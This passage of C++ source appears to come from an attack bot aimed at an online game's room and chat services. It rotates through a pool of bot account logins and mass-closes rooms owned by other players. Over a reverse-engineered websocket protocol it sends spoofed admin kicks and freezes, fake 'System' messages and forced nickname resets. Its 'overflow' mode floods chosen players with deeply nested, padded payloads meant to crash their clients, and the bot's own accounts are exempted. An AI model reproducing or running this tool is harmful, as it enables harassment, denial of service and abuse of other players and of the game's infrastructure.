    }
    if ((!raw.is_array() || raw.empty()) && !raw.is_object()) {
        std::string poolFile = envStr("MW_POOL_FILE", "mw_bot_pool.json");
        std::ifstream ifs(poolFile);
        if (!ifs.is_open()) ifs.open("../mw_bot_pool.json");
        if (ifs.is_open()) {
            try { ifs >> raw; } catch (...) {}
        }
    }
    json arr = raw.is_object() ? json::array({raw}) : raw;
    if (arr.is_array()) {
        for (const auto& el : arr) {
            if (!el.is_object()) continue;
            int64_t u = jint(el, "uin", 0);
            std::string p = jstr(el, "passwd");
            std::string d = jstr(el, "dev_id");
            if (u > 1000 && !p.empty() && !d.empty()) {
                gPool.push_back({u, p, d});
                gAllPool.push_back({u, p, d});
                gOwnedUins.insert(std::to_string(u));
            }
        }
    }
}

json acchmPost(const std::string& endpoint, const json& body, const std::string& devId, const std::string& sessId) {
    int64_t ts = (int64_t)nowSec();
    std::string reqId = md5Hex(devId + std::to_string(ts) + randomHex(4));
    std::string miniPayload =
        std::string("country_os=") + CONFIG::COUNTRY +
        "&device_apn=1&device_id=" + devId +
        "&device_ip=&device_plat=0&lang=" + CONFIG::LANG +
        "&session_id=" + sessId;
    std::string bodyStr = body.dump();
    std::string sortedQ = "request_id=" + reqId + "&sign_ver=2&timestamp=" + std::to_string(ts);
    std::string sign = md5Hex(miniPayload + sortedQ + bodyStr + CONFIG::ACCHM_HTTP_KEY);
    std::string url = std::string(CONFIG::ACC_AUTH_URL) + endpoint + "?sign_ver=2&request_id=" + reqId
                    + "&timestamp=" + std::to_string(ts) + "&sign=" + sign;
    HttpResp hr = httpReq("POST", url, bodyStr, {
        {"Content-Type", "application/json"},
        {"MN-PAYLOAD", miniPayload}
    }, 8000);
    if (!hr.ok()) return nullptr;
    try { return json::parse(hr.body); } catch (...) { return nullptr; }
}

bool loginAccountForS2(const PoolAccount& acc, AuthToken& outTok) {
    std::string sessId = md5Hex(acc.devId + std::to_string((int64_t)nowSec()));
    json body = {
        {"mode", "uin"},
        {"data", {{"uin", acc.uin}, {"passwd", acc.passwd}}},
        {"attach", {
            {"env", CONFIG::ENV},
            {"channel", CONFIG::CHANNEL},
            {"app_version", CONFIG::APP_VER},
            {"device_id", acc.devId},
            {"lang", CONFIG::LANG},
            {"client_type", CONFIG::CLIENT_TYPE},
            {"session_id", sessId}
        }}
    };
    json reg = acchmPost("auth/login", body, acc.devId, sessId);
    if (!reg.is_object() || jint(reg, "code", -1) != 0) return false;
    if (!reg.contains("data") || !reg["data"].is_object()
        || !reg["data"].contains("authinfo") || !reg["data"]["authinfo"].is_object()) return false;
    std::string token = jstr(reg["data"]["authinfo"], "token");
    if (token.empty()) return false;
    std::string s2, s2t;
    if (!fetchWsS2(acc.uin, token, acc.devId, s2, s2t)) return false;
    outTok = {acc.uin, s2, s2t, nowSec()};
    return true;
}

size_t gPoolCursor = 0;

AuthToken ensureAuth(bool forceRefresh = false) {
    std::lock_guard<std::mutex> lk(gAuthMtx);
    double now = nowSec();
    if (!gActiveAuth.s2.empty()) {
        double age = now - gActiveAuth.ts;
        if (!forceRefresh && age < CONFIG::AUTH_TTL_SEC) return gActiveAuth;
        // Guard against parallel createCloudRoom retries hammering acchm login.
        if (forceRefresh && age < CONFIG::AUTH_FORCE_MIN_AGE_SEC) return gActiveAuth;
    }
    if (gPool.empty()) {
        if (now - gLastMissingLogTs >= 30.0) {
            gLastMissingLogTs = now;
            std::printf("%s [auth] ERROR: Missing accounts in MW_BOT_POOL_JSON / mw_bot_pool.json\n", timeStr().c_str());
            std::fflush(stdout);
        }
        return AuthToken{};
    }

    const size_t nPool = gPool.size();
    const size_t maxTries = std::min<size_t>(nPool, 12);
    size_t startIdx = (gPoolCursor < nPool) ? gPoolCursor : 0;
    if (forceRefresh && nPool > 1) {
        startIdx = (startIdx + 1) % nPool;
    }
    for (size_t step = 0; step < maxTries; ++step) {
        size_t idx = (startIdx + step) % nPool;
        const PoolAccount& acc = gPool[idx];
        AuthToken tok;
        if (loginAccountForS2(acc, tok)) {
            gPoolCursor = idx;
            gActiveAuth = tok;
            gAuthByUin[tok.uin] = tok;
            std::printf("%s [auth] Minted fresh s2/s2t via pool #%zu (UIN %lld)\n",
                        timeStr().c_str(), idx + 1, (long long)tok.uin);
            std::fflush(stdout);
            return gActiveAuth;
        }
        std::printf("%s [auth] Login failed for pool #%zu (UIN %lld), trying next...\n",
                    timeStr().c_str(), idx + 1, (long long)acc.uin);
        std::fflush(stdout);
    }
    if (!forceRefresh && !gActiveAuth.s2.empty() && (now - gActiveAuth.ts < CONFIG::AUTH_TTL_SEC)) {
        return gActiveAuth;
    }
    return AuthToken{};
}

AuthToken ensureAuthForUin(int64_t targetUin) {
    if (targetUin <= 1000) return ensureAuth(false);
    double now = nowSec();
    {
        std::lock_guard<std::mutex> lk(gAuthMtx);
        auto it = gAuthByUin.find(targetUin);
        if (it != gAuthByUin.end() && !it->second.s2.empty() && (now - it->second.ts < CONFIG::AUTH_TTL_SEC)) {
            return it->second;
        }
        for (const auto& acc : gAllPool) {
            if (acc.uin == targetUin) {
                AuthToken tok;
                if (loginAccountForS2(acc, tok)) {
                    gAuthByUin[targetUin] = tok;
                    return tok;
                }
                break;
            }
        }
    }
    return ensureAuth(false);
}

void invalidateAuthForUin(int64_t targetUin) {
    std::lock_guard<std::mutex> lk(gAuthMtx);
    gAuthByUin.erase(targetUin);
}

bool isOwnedUin(const std::string& uin) {
    std::lock_guard<std::mutex> lk(gAuthMtx);
    return gOwnedUins.count(trim(uin)) > 0;
}

// ---------------------------------------------------------------------------
// Cloud Room List & Create Operations
// ---------------------------------------------------------------------------
std::vector<json> listMapRooms(const std::string& wid) {
    for (int attempt = 0; attempt < 2; ++attempt) {
        AuthToken tok = ensureAuth(attempt > 0);
        if (tok.s2.empty()) return {};
        int64_t ts = (int64_t)nowSec();
        std::string auth = md5Hex(tok.s2 + std::to_string(ts));
        std::string aidMd5 = md5Hex("{\"aid\":\"" + wid + "\"}");
        std::string url = std::string(CONFIG::CLOUD_API_URL) + "/api/v2/room/listAllRoom?signType=client&appid=1000"
                        + "&country=VN&language=10&channel=999&md5=" + aidMd5
                        + "&ts=" + std::to_string(ts) + "&sign=" + auth + "&auth=" + auth
                        + "&s2t=" + tok.s2t + "&uin=" + std::to_string(tok.uin);
        std::string body = "uin=" + std::to_string(tok.uin) + "&s2t=" + tok.s2t + "&ts=" + std::to_string(ts)
                         + "&auth=" + auth + "&aid=" + wid
                         + "&appid=1000&apiid=999&cltapiid=999&channel=999"
                         + "&cltversion=" + std::to_string(CONFIG::APP_VER)
                         + "&version=" + CONFIG::APP_VER_STR + "&country=VN&language=10&env=10";
        HttpResp hr = httpReq("POST", url, body, {
            {"Content-Type", "application/x-www-form-urlencoded"}
        }, 6000);
        if (!hr.ok() && hr.body.empty()) return {};
        json data;
        try { data = json::parse(hr.body); } catch (...) { return {}; }
        if (jint(data, "code", -1) != 0) {
            if (attempt == 0) continue;
            return {};
        }
        std::vector<json> out;
        if (data.contains("data") && data["data"].is_array()) {
            for (const auto& item : data["data"]) {
                if (!item.is_object()) continue;
                std::string rid = jstr(item, "roomId");
                if (rid.empty()) continue;
                size_t us = rid.find('_');
                std::string owner = (us != std::string::npos) ? rid.substr(0, us) : "";
                json uinList = json::array();
                if (item.contains("uinList") && item["uinList"].is_array()) {
                    for (const auto& u : item["uinList"]) {
                        std::string usStr = u.is_string() ? u.get<std::string>()
                                          : (u.is_number_integer() ? std::to_string(u.get<int64_t>()) : "");
                        if (!usStr.empty()) uinList.push_back(usStr);
                    }
                }
                out.push_back(json{{"room_id", rid}, {"map_id", wid}, {"owner_uin", owner}, {"uin_list", uinList}});
            }
        }
        return out;
    }
    return {};
}

json createCloudRoom(const std::string& wid, int maxPlayer, const std::string& password) {
    for (int attempt = 0; attempt < 2; ++attempt) {
        AuthToken tok = ensureAuth(attempt > 0);
        if (tok.s2.empty()) return json{{"ok", false}, {"error", "no_s2"}};
        int64_t ts = (int64_t)nowSec();
        std::string auth = md5Hex(tok.s2 + std::to_string(ts));
        std::string gsid = "mw_" + std::to_string(tok.uin) + "_" + std::to_string(ts) + "_" + std::to_string(nowMs() % 100000);
        std::string url = std::string(CONFIG::CLOUD_BASE_URL) + "/v2/room/create";
        std::string body =
            "uin=" + std::to_string(tok.uin) +
            "&s2t=" + urlEncode(tok.s2t) +
            "&ts=" + std::to_string(ts) +
            "&auth=" + auth +
            "&aid=" + urlEncode(wid) +
            "&max_player=" + std::to_string(std::max(1, std::min(maxPlayer, 40))) +
            "&mode=6&style=0&password=" + urlEncode(password) +
            "&appid=1002&apiid=999&cltapiid=999&channel=999" +
            "&cltversion=" + std::to_string(CONFIG::APP_VER) +
            "&version=" + urlEncode(CONFIG::APP_VER_STR) +
            "&country=VN&language=10&env=10&game_session_id=" + urlEncode(gsid);

        HttpResp hr = httpReq("POST", url, body, {
            {"Content-Type", "application/x-www-form-urlencoded"}
        }, 15000);
        if (!hr.ok() && hr.body.empty()) return json{{"ok", false}, {"error", hr.error}};
        json data;
        try { data = json::parse(hr.body); } catch (...) { return json{{"ok", false}, {"error", "bad_json"}}; }
        int code = (int)jint(data, "code", -1);
        std::string rid = jstr(data, "roomid");
        if (code == 0 && !rid.empty()) {
            return json{{"ok", true}, {"room_id", rid}};
        }
        if (attempt == 0) continue;
        return json{{"ok", false}, {"code", code}, {"msg", jstr(data, "msg")}};
    }
    return json{{"ok", false}, {"error", "create_failed"}};
}

json closeCloudRoom(const std::string& roomId, const std::string& mapId = "") {
    std::string rid = trim(roomId);
    if (rid.empty()) return json{{"ok", false}, {"error", "empty_room_id"}};
    std::string wid = trim(mapId);

    int64_t ownerUin = 0;
    size_t usPos = rid.find('_');
    if (usPos != std::string::npos) {
        std::string pref = rid.substr(0, usPos);
        if (isAllDigits(pref)) {
            try { ownerUin = std::stoll(pref); } catch (...) {}
        }
    }

    for (int attempt = 0; attempt < 2; ++attempt) {
        if (attempt > 0 && ownerUin > 1000) invalidateAuthForUin(ownerUin);
        AuthToken tok = (ownerUin > 1000) ? ensureAuthForUin(ownerUin) : ensureAuth(attempt > 0);
        if (tok.s2.empty()) return json{{"ok", false}, {"room_id", rid}, {"error", "no_s2"}};

        int64_t ts = (int64_t)nowSec();
        std::string auth = md5Hex(tok.s2 + std::to_string(ts));
        std::string url = std::string(CONFIG::CLOUD_BASE_URL) + "/v2/room/close";
        std::string body =
            "uin=" + std::to_string(tok.uin) +
            "&s2t=" + urlEncode(tok.s2t) +
            "&ts=" + std::to_string(ts) +
            "&auth=" + auth +
            "&room_id=" + urlEncode(rid) +
            "&appid=1002&apiid=999&cltapiid=999&channel=999" +
            "&cltversion=" + std::to_string(CONFIG::APP_VER) +
            "&version=" + urlEncode(CONFIG::APP_VER_STR) +
            "&country=" + CONFIG::COUNTRY +
            "&language=10&env=" + std::to_string(CONFIG::ENV);
        if (!wid.empty()) body += "&aid=" + urlEncode(wid);

        HttpResp hr = httpReq("POST", url, body, {
            {"Content-Type", "application/x-www-form-urlencoded"}
        }, 8000);
        if (!hr.ok() && hr.body.empty()) {
            if (attempt == 0) continue;
            return json{{"ok", false}, {"room_id", rid}, {"error", hr.error}};
        }
        json data;
        try { data = json::parse(hr.body); } catch (...) {
            return json{{"ok", false}, {"room_id", rid}, {"error", "bad_json"}};
        }
        int code = (int)jint(data, "code", -1);
        if (code == 0 || code == 1) {
            return json{
                {"ok", code == 0},
                {"already_closed", code == 1},
                {"code", code},
                {"room_id", rid},
                {"msg", jstr(data, "msg")}
            };
        }
        if (attempt == 0) continue;
        return json{{"ok", false}, {"code", code}, {"room_id", rid}, {"msg", jstr(data, "msg")}};
    }
    return json{{"ok", false}, {"room_id", rid}, {"error", "close_failed"}};
}

std::mutex gCpMtx;
SockType gCpSock = BAD_SOCK;
double gCpLastTs = 0.0;
int64_t gCpSelfUin = CONFIG::DEFAULT_MAIN_UIN;

void cpCloseUnlocked() {
    if (gCpSock != BAD_SOCK) {
        closeSock(gCpSock);
        gCpSock = BAD_SOCK;
    }
}

std::vector<uint8_t> cpEncrypt(const std::string& raw) {
    std::vector<uint8_t> out(raw.size());
    for (size_t i = 0; i < raw.size(); ++i) {
        uint32_t val = (uint8_t)raw[i];
        out[i] = (uint8_t)((((val << 3) + (val >> 5)) & 0xFF) ^ CONFIG::CP_ENC_KEY[i & 3]);
    }
    return out;
}

std::string cpDecrypt(const std::vector<uint8_t>& enc) {
    std::string out(enc.size(), '\0');
    for (size_t i = 0; i < enc.size(); ++i) {
        uint32_t x = ((uint32_t)enc[i] ^ CONFIG::CP_ENC_KEY[i & 3]) & 0xFF;
        out[i] = (char)(uint8_t)(((x << 5) + (x >> 3)) & 0xFF);
    }
    return out;
}

bool cpRecvExact(SockType s, uint8_t* dst, size_t n) {
    size_t got = 0;
    while (got < n) {
        int r = (int)recv(s, reinterpret_cast<char*>(dst + got), (int)(n - got), 0);
        if (r <= 0) return false;
        got += (size_t)r;
    }
    return true;
}

std::vector<uint8_t> gCpExtra;

bool cpWsSendFrame(SockType s, const uint8_t* payload, size_t len, uint8_t opcode = 2);

bool cpWsRecvFrame(SockType s, std::vector<uint8_t>& outPayload) {
    auto recvBuf = [&](uint8_t* dst, size_t n) -> bool {
        size_t got = 0;
        if (!gCpExtra.empty()) {
            size_t take = std::min(n, gCpExtra.size());
            std::memcpy(dst, gCpExtra.data(), take);
            gCpExtra.erase(gCpExtra.begin(), gCpExtra.begin() + (ptrdiff_t)take);
            got += take;
        }
        return (got == n) || cpRecvExact(s, dst + got, n - got);
    };
    while (true) {
        uint8_t hdr[2]{};
        if (!recvBuf(hdr, 2)) return false;
        uint8_t op = hdr[0] & 0x0F;
        uint64_t len = hdr[1] & 0x7F;
        if (len == 126) {
            uint8_t ext[2]{};
            if (!recvBuf(ext, 2)) return false;
            len = ((uint64_t)ext[0] << 8) | ext[1];
        } else if (len == 127) {
            uint8_t ext[8]{};
            if (!recvBuf(ext, 8)) return false;
            len = 0;
            for (int i = 0; i < 8; ++i) len = (len << 8) | ext[i];
        }
        if (len > (16ULL << 20)) return false;
        uint8_t mask[4]{};
        bool masked = (hdr[1] & 0x80) != 0;
        if (masked && !recvBuf(mask, 4)) return false;
        std::vector<uint8_t> data((size_t)len);
        if (len > 0 && !recvBuf(data.data(), (size_t)len)) return false;
        if (masked) for (size_t i = 0; i < data.size(); ++i) data[i] ^= mask[i & 3];
        if (op == 8) return false;
        if (op == 9) { cpWsSendFrame(s, data.data(), data.size(), 10); continue; }
        if (op == 1 || op == 2) { outPayload = std::move(data); return true; }
    }
}

bool cpWsSendFrame(SockType s, const uint8_t* payload, size_t len, uint8_t opcode) {
    uint8_t mask[4];
    randomBytes(mask, 4);
    std::vector<uint8_t> frame;
    frame.reserve(14 + len);
    frame.push_back((uint8_t)(0x80 | (opcode & 0x0F)));
    if (len < 126) {
        frame.push_back((uint8_t)(0x80 | len));
    } else if (len < 65536) {
        frame.push_back(0x80 | 126);
        frame.push_back((uint8_t)((len >> 8) & 0xFF));
        frame.push_back((uint8_t)(len & 0xFF));
    } else {
        frame.push_back(0x80 | 127);
        uint64_t n64 = len;
        for (int i = 7; i >= 0; --i) {
            frame.push_back((uint8_t)((n64 >> (i * 8)) & 0xFF));
        }
    }
    frame.insert(frame.end(), mask, mask + 4);
    for (size_t i = 0; i < len; ++i) frame.push_back(payload[i] ^ mask[i & 3]);
    return sendAllBytes(s, frame.data(), frame.size());
}

SockType cpEnsureUnlocked(int64_t selfUin) {
    double now = nowSec();
    if (selfUin > 1000) gCpSelfUin = selfUin;
    if (gCpSock != BAD_SOCK && (now - gCpLastTs < 180.0)) return gCpSock;
    cpCloseUnlocked();

    int64_t uin = (gCpSelfUin > 1000) ? gCpSelfUin : CONFIG::DEFAULT_MAIN_UIN;
    int64_t ts = (int64_t)now;
    std::string auth = md5Hex(std::to_string(ts) + CONFIG::CHATPUSH_KEY + std::to_string(uin));
    std::string lbUrl = std::string(CONFIG::CHATPUSH_LB_HOST) + "/minilb/alloc/?uid=" + std::to_string(uin)
                      + "&time=" + std::to_string(ts) + "&auth=" + auth;

    HttpResp lbHttp = httpReq("GET", lbUrl, "", {}, 5000);
    if (!lbHttp.ok()) return BAD_SOCK;
    json lb;
    try { lb = json::parse(lbHttp.body); } catch (...) { return BAD_SOCK; }
    if (!lb.is_object() || jint(lb, "code", -1) != 0 || !lb.contains("data") || !lb["data"].is_object()) {
        return BAD_SOCK;
    }
    std::string hostPort = jstr(lb["data"], "host");
    std::string token = jstr(lb["data"], "token");
    size_t colon = hostPort.find(':');
    if (colon == std::string::npos) return BAD_SOCK;
    std::string host = hostPort.substr(0, colon);
    std::string portStr = hostPort.substr(colon + 1);

    addrinfo hints{};
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    if (getaddrinfo(host.c_str(), portStr.c_str(), &hints, &res) != 0 || !res) return BAD_SOCK;
    SockType sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock == BAD_SOCK) { freeaddrinfo(res); return BAD_SOCK; }
    setSockTimeout(sock, 5000);
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
        freeaddrinfo(res);
        closeSock(sock);
        return BAD_SOCK;
    }
    freeaddrinfo(res);

    uint8_t keyRaw[16];
    randomBytes(keyRaw, 16);
    std::string path = "/minigate/gate/?uid=" + std::to_string(uin) + "&token=" + token
                     + "&time=" + std::to_string(ts) + "&auth=" + auth
                     + "&cltversion=67345&apiid=999&reconnect=0";
    std::string handshake =
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + hostPort + "\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: " + base64Encode(keyRaw, 16) + "\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n";
    if (!sendAllBytes(sock, handshake.data(), handshake.size())) { closeSock(sock); return BAD_SOCK; }

    std::string hdr;
    char buf[2048];
    while (hdr.find("\r\n\r\n") == std::string::npos) {
        int r = (int)recv(sock, buf, sizeof(buf), 0);
        if (r <= 0) { closeSock(sock); return BAD_SOCK; }
        hdr.append(buf, (size_t)r);
        if (hdr.size() > 16384) { closeSock(sock); return BAD_SOCK; }
    }
    size_t endHdr = hdr.find("\r\n\r\n");
    if (hdr.substr(0, hdr.find("\r\n")).find("101") == std::string::npos) { closeSock(sock); return BAD_SOCK; }
    gCpExtra.clear();
    if (endHdr + 4 < hdr.size()) gCpExtra.assign(hdr.begin() + (ptrdiff_t)(endHdr + 4), hdr.end());
    gCpSock = sock;
    gCpLastTs = nowSec();
    return sock;
}

int gCpSeq = 100;

std::pair<int, json> cpRpc(const std::string& method, const json& args, int64_t selfUin, bool oneway, double timeoutSec) {
    std::lock_guard<std::mutex> lk(gCpMtx);
    for (int attempt = 0; attempt < 2; ++attempt) {
        SockType sock = cpEnsureUnlocked(selfUin);
        if (sock == BAD_SOCK) continue;
        setSockTimeout(sock, (int)std::max(500.0, timeoutSec * 1000.0));
        gCpSeq = (gCpSeq + 1) % 900000 + 100;
        int seq = oneway ? 0 : gCpSeq;
        int64_t msec = nowMs() % 100000000LL;
        json pkt = json::array({0, "buddysvr", method, seq, msec, args.is_array() ? args : json::array(), json::object()});
        auto enc = cpEncrypt(pkt.dump(-1, ' ', false, json::error_handler_t::replace));
        if (!cpWsSendFrame(sock, enc.data(), enc.size(), 2)) { cpCloseUnlocked(); continue; }
        gCpLastTs = nowSec();
        if (oneway) return {0, json()};
        double deadline = nowSec() + timeoutSec;
        bool failed = false;
        while (nowSec() < deadline) {
            std::vector<uint8_t> frame;
            if (!cpWsRecvFrame(sock, frame)) { failed = true; break; }
            json msg;
            try { msg = json::parse(cpDecrypt(frame)); } catch (...) { continue; }
            if (!msg.is_array() || msg.empty()) continue;
            if (msg[0].is_number_integer() && msg[0].get<int>() == 11 && msg.size() >= 4) {
                auto ackEnc = cpEncrypt(json::array({11, msg[3]}).dump());
                cpWsSendFrame(sock, ackEnc.data(), ackEnc.size(), 2);
                continue;
            }
            if (msg[0].is_number_integer() && msg[0].get<int>() == 1) {
                if (msg.size() >= 6 && msg[5].is_array() && msg[3].is_number_integer() && msg[3].get<int>() == seq) {
                    int rCode = (!msg[5].empty() && msg[5][0].is_number_integer()) ? msg[5][0].get<int>() : -1;
                    return {rCode, (msg[5].size() >= 2) ? msg[5][1] : json()};
                }
                if (msg.size() >= 3 && msg[1].is_number_integer() && msg[1].get<int>() == seq) {
                    int rCode = msg[2].is_number_integer() ? msg[2].get<int>() : -1;
                    return {rCode, (msg.size() >= 4) ? msg[3] : json()};
                }
            }
        }
        if (failed) cpCloseUnlocked();
    }
    return {-1, json()};
}

json cpQueryFriendInfo(int64_t targetUin, int64_t selfUin = 0) {
    auto [code, info] = cpRpc("friend_info", json::array({targetUin, true}), selfUin, false, 4.0);
    return (code == 0 && info.is_object()) ? info : json();
}

json cpBatchFriendInfo(const std::vector<int64_t>& uins, int64_t selfUin = 0) {
    json clean = json::array();
    for (int64_t u : uins) {
        if (u > 1000) clean.push_back(u);
    }
    if (clean.empty()) return json::object();
    auto [code, info] = cpRpc("batch_friend_info", json::array({clean}), selfUin, false, 4.0);
    return (code == 0 && info.is_object()) ? info : json::object();
}

json parseLuaStatusinfo(const json& statusinfo) {
    json res = {{"state", "offline"}, {"room_id", ""}, {"room_password", ""}, {"room_name", ""}, {"map_id", ""}, {"cur_p", nullptr}, {"max_p", nullptr}};
    if (!statusinfo.is_array() || statusinfo.empty()) return res;
    if (!statusinfo[0].is_null()) res["state"] = statusinfo[0].is_string() ? statusinfo[0].get<std::string>() : statusinfo[0].dump();
    if (statusinfo.size() >= 2 && !statusinfo[1].is_null()) {
        res["room_id"] = statusinfo[1].is_string() ? statusinfo[1].get<std::string>()
                       : (statusinfo[1].is_number_integer() ? std::to_string(statusinfo[1].get<int64_t>()) : "");
    }
    std::string sblob = (statusinfo.size() >= 3 && statusinfo[2].is_string()) ? statusinfo[2].get<std::string>() : "";
    if (!sblob.empty()) {
        auto extractStr = [&](const char* key) -> std::string {
            std::string pat = std::string("[\"") + key + "\"]=\"";
            size_t p = sblob.find(pat);
            if (p == std::string::npos) return "";
            p += pat.size();
            size_t e = sblob.find('"', p);
            return (e != std::string::npos) ? sblob.substr(p, e - p) : "";
        };
        auto extractInt = [&](const char* key, int& outVal) -> bool {
            std::string pat = std::string("[\"") + key + "\"]=";
            size_t p = sblob.find(pat);
            if (p == std::string::npos) return false;
            p += pat.size();
            size_t e = p;
            while (e < sblob.size() && sblob[e] >= '0' && sblob[e] <= '9') ++e;
            if (e == p) return false;
            outVal = std::stoi(sblob.substr(p, e - p));
            return true;
        };
        std::string rn = extractStr("roomname"); if (!rn.empty()) res["room_name"] = rn;
        std::string pw = extractStr("hostPassword"); if (!pw.empty()) res["room_password"] = pw;
        std::string mid = extractStr("mapId"); if (mid.empty()) mid = extractStr("worldId");
        if (!mid.empty()) res["map_id"] = mid;
        int cp = 0; if (extractInt("curPlayerNum", cp) || extractInt("curPlayer", cp)) res["cur_p"] = cp;
        int mp = 0; if (extractInt("maxPlayerNum", mp)) res["max_p"] = mp;
    }
    return res;
}

bool cpRoutemore(const std::string& evName, int64_t targetUin, const std::vector<json>& params, int64_t selfUin = 0) {
    json args = json::array({evName, std::to_string(targetUin)});
    for (const auto& p : params) args.push_back(p);
    auto [code, _] = cpRpc("routemore", args, selfUin, true, 3.0);
    return code == 0;
}

std::pair<bool, std::string> cpSendDirect(
    int64_t targetUin,
    const std::string& modeStr,
    const std::string& msgText = "",
    int count = 1,
    int payloadLen = 1024,
    const std::string& vectorMode = "all",
    int64_t selfUin = 0
) {
    if (targetUin <= 1000 || isOwnedUin(std::to_string(targetUin))) {
        return {false, "skip_own_or_invalid"};
    }
    int64_t myUin = (selfUin > 1000) ? selfUin : CONFIG::DEFAULT_MAIN_UIN;
    bool ok = false;
    std::string m = toLowerAscii(modeStr);
    if (m == "kick") {
        ok = cpRoutemore("gm.kick", targetUin, {json{{"FreezeEndTime", 999999999}}}, myUin) || ok;
        ok = cpRoutemore("gm.kick", targetUin, {0}, myUin) || ok;
        ok = cpRoutemore("gm.kick", targetUin, {54188}, myUin) || ok;
        return {ok, "gm.kick"};
    }
    if (m == "capture") {
        int rounds = std::max(1, std::min(count, 25));
        for (int i = 0; i < rounds; ++i) {
            ok = cpRoutemore("data.capture", targetUin, {54188}, myUin) || ok;
            ok = cpRoutemore("gm.kick", targetUin, {0}, myUin) || ok;
        }
        return {ok, "data.capture+gm.kick(" + std::to_string(rounds) + "x)"};
    }
    if (m == "tips") {
        ok = cpRoutemore("teamservice.notifyMember", targetUin, {
            json{{"Type", "NotifyTips"}, {"Text", msgText}, {"ExceptIds", 1000}}
        }, myUin) || ok;
        ok = cpRoutemore("speek", targetUin, {
            msgText, myUin,
            json{{"Uin", myUin}, {"RoleInfo", json{{"NickName", msgText}, {"Model", 1}, {"SkinID", 0}}}}
        }, myUin) || ok;
        return {ok, "tips"};
    }
    if (m == "resetnick") {
        ok = cpRoutemore("SocialHallDataMgr.organize_team_resp", targetUin, {json{{"code", 1}}}, myUin) || ok;
        ok = cpRoutemore("speek", targetUin, {
            msgText, myUin,
            json{{"Uin", myUin}, {"RoleInfo", json{{"NickName", "System"}, {"Model", 1}, {"SkinID", 0}}}}
        }, myUin) || ok;
        ok = cpRoutemore("sys.resetnick.update", targetUin, {json{{"active180", 1}}}, myUin) || ok;
        return {ok, "resetnick"};
    }
    if (m == "overflow" || m == "data_overflow") {
        int rounds = std::max(1, std::min(count > 0 ? count : 120, 400));
        int plen = std::max(64, std::min(payloadLen > 0 ? payloadLen : 1024, 4096));
        std::string vec = toLowerAscii(vectorMode.empty() ? "all" : vectorMode);
        std::string padBlock((size_t)plen, 'X');
        std::string pad128 = padBlock.substr(0, std::min<size_t>(128, padBlock.size()));
        std::string pad256 = padBlock.substr(0, std::min<size_t>(256, padBlock.size()));
        json nestedNode = json{{"v", padBlock}};
        int depth = (vec == "all" || vec == "stack") ? 48 : 16;
        for (int d = 0; d < depth; ++d) nestedNode = json{{"n", nestedNode}, {"p", pad128}};
        int64_t baseTs = (int64_t)nowSec();
        for (int i = 1; i <= rounds; ++i) {
            int64_t whoId = 1000000000LL + i;
            if (vec == "all" || vec == "heap" || vec == "stack") {
                json batchItems = json::array();
                for (int j = 1; j <= 20; ++j) batchItems.push_back(json::array({1000000000LL + j, baseTs + (int64_t)i * 20 + j, padBlock}));
                ok = cpRoutemore("speek", targetUin, {
                    padBlock + "_" + std::to_string(i), whoId,
                    json{{"Uin", whoId}, {"RoleInfo", json{{"NickName", pad256}, {"Model", 1}, {"SkinID", 0}}}, {"ext", nestedNode}}
                }, myUin) || ok;
                ok = cpRoutemore("chat_query", targetUin, {batchItems}, myUin) || ok;
                ok = cpRoutemore("FriendTraceMgr.trace_confirm_resp", targetUin, {
                    json{{"acptValue", 1}, {"outTime", baseTs + 3600 + i}, {"hostGameTk", nestedNode}}
                }, myUin) || ok;
            }
            if (vec == "all" || vec == "freeze") {
                ok = cpRoutemore("FriendTraceMgr.trace_confirm_req", targetUin, {json{{"playerName", pad256 + "_" + std::to_string(i)}}}, myUin) || ok;
                ok = cpRoutemore("SocialHallDataMgr.organize_team_req", targetUin, {json{{"token", pad256 + "_" + std::to_string(i)}}}, myUin) || ok;
            }
        }
        return {ok, "overflow_" + vec + "(" + std::to_string(rounds) + "x)"};
    }
    if (m == "routemore_all") {
        ok = cpRoutemore("friend.reconnencted", targetUin, {json::object()}, myUin) || ok;
        ok = cpRoutemore("mail.item.notify", targetUin, {}, myUin) || ok;
        ok = cpRoutemore("mail.update", targetUin, {}, myUin) || ok;
        ok = cpRoutemore("mapbag.update", targetUin, {0}, myUin) || ok;
        ok = cpRoutemore("mapstore.update", targetUin, {0}, myUin) || ok;
        ok = cpRoutemore("recharge.ok", targetUin, {}, myUin) || ok;
        ok = cpRoutemore("TeamVocieManage.TeamVocieOption", targetUin, {json{{"isBanAllMisc", true}, {"isBanSigMisc", false}, {"status", false}}}, myUin) || ok;
        return {ok, "routemore_all"};
    }
    return {false, "unknown_mode"};
}

bool kickCrashUin(int64_t targetUin, int64_t selfUin) {
    if (targetUin <= 1000 || isOwnedUin(std::to_string(targetUin))) return false;
    bool ok = false;
    ok = cpRoutemore("gm.kick", targetUin, {json{{"FreezeEndTime", 999999999}}}, selfUin) || ok;
    ok = cpRoutemore("gm.kick", targetUin, {0}, selfUin) || ok;
    ok = cpRoutemore("gm.kick", targetUin, {54188}, selfUin) || ok;
    ok = cpRoutemore("data.capture", targetUin, {54188}, selfUin) || ok;
    return ok;
}

enum class CloseMode { OWNED_ONLY, OTHER_ONLY, ALL_ROOMS };

struct RoomCloseDetail {
    std::string rid;
    std::string wid;
    std::string mname;
    std::string owner;
    bool closedApi = false;
    int kicked = 0;
};

struct CloseBatchResult {
    std::vector<RoomCloseDetail> items;
    int closedCnt = 0;
    int kickedCnt = 0;
};

const char* closeModeLabel(CloseMode m) {
    if (m == CloseMode::OTHER_ONLY) return "close_other";
    if (m == CloseMode::ALL_ROOMS) return "close_all";
    return "close_owned";
}

CloseBatchResult closeCloudRoomsDetailed(
    const std::vector<std::pair<std::string, std::string>>& mapList,
    CloseMode mode,
    bool dryRun,
    const std::set<std::string>& extraOwnedIds = {}
) {
    CloseBatchResult out;
    AuthToken auth = ensureAuth(false);
    std::vector<std::future<std::tuple<std::string, std::string, std::vector<json>>>> listFuts;
    for (const auto& [wid, mname] : mapList) {
        listFuts.push_back(std::async(std::launch::async, [wid, mname]() {
            return std::make_tuple(wid, mname, listMapRooms(wid));
        }));
    }
    struct TargetRoom { std::string rid; std::string wid; std::string mname; std::string owner; std::vector<std::string> uins; };
